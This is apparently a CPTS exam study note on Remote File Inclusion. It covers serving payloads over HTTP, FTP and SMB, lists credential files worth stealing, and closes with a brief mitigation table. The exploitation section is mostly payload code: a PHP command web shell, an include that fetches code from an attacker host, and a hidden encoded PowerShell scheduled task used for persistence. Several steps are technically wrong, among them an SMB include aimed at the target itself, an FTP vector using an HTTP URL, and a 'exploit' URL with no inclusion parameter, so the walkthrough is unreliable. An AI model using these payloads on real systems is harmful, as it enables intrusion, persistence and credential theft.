```markdown
---
tags:
  - cpts
  - penetration-testing
  - rfi-servers
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# RFI Servers

> **🎯 Objective:** Understand and exploit Remote File Inclusion (RFI) vulnerabilities using various server setups.

---

## 📋 Overview

Remote File Inclusion (RFI) is a web application vulnerability that allows an attacker to include arbitrary files from remote servers. This can be exploited to execute malicious code or gain unauthorized access to sensitive data.

**Key Concepts:**
- Remote File Inclusion
- HTTP Server Setup
- FTP Server Setup
- SMB Server Setup

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
python3 -m http.server 80
python3 -m pyftpdlib -p 21
impacket-smbserver share /path/to/directory
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| RFI vulnerability in PHP script | Code execution on the server | High |
| Unrestricted file upload | Arbitrary code execution | Critical |

### Misconfiguration Checklist
- [ ] Insecure `include` directives in PHP scripts
- [ ] Missing input validation for user-supplied URLs
- [ ] Open FTP and SMB services without proper authentication

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: RFI via HTTP Server
```bash
python3 -m http.server 80
```

Upload a malicious PHP file to the server:
```php
<?php system($_GET['cmd']); ?>
```
Exploit the RFI vulnerability:
```bash
http://<TARGET_IP>/path/to/malicious.php?cmd=id
```

### Attack Vector 2: RFI via FTP Server
```bash
python3 -m pyftpdlib -p 21
```

Upload a malicious PHP file to the server and include it in the vulnerable script:
```php
<?php include 'http://<ATTACKER_IP>/malicious.php'; ?>
```

### Attack Vector 3: RFI via SMB Server
```bash
impacket-smbserver share /path/to/directory
```

Upload a malicious PHP file to the server and include it in the vulnerable script:
```php
<?php include '\\<TARGET_IP>\share\malicious.php'; ?>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami /all
net localgroup administrators
```

### Persistence & Lateral Movement
```bash
schtasks /create /tn "update" /tr "cmd.exe /c powershell -nop -w hidden -enc <BASE64_ENCODED_PAYLOAD>"
```

---

## 🗺️ Exam Mental Model

```text
RFI -> HTTP Server (python3 -m http.server 80)
      FTP Server (python3 -m pyftpdlib -p 21)
      SMB Server (impacket-smbserver share /path/to/directory)
```

> [!SUCCESS] RFI Rule of Thumb
> Always validate user input and restrict file inclusion to trusted sources.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| RFI via HTTP Server | Monitor for unusual HTTP requests | Use secure coding practices, validate inputs |
| RFI via FTP Server | Log FTP activity | Restrict access to FTP services |
| RFI via SMB Server | Monitor SMB traffic | Secure SMB configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Validate user input in PHP scripts.
> 2. Use secure coding practices to prevent RFI vulnerabilities.
> 3. Restrict access to FTP and SMB services.

---

## 🔗 Related Topics

- [[rfi-vulnerabilities]]
- [[secure-coding-practices]]
- [[web-application-security]]

---

## 🧪 Practice

- [ ] HTB Room: {{HTB_ROOM}}
- [ ] CTF Challenge: {{CTF_CHALLENGE}}
- [ ] Reproduce exploit manually without tools
```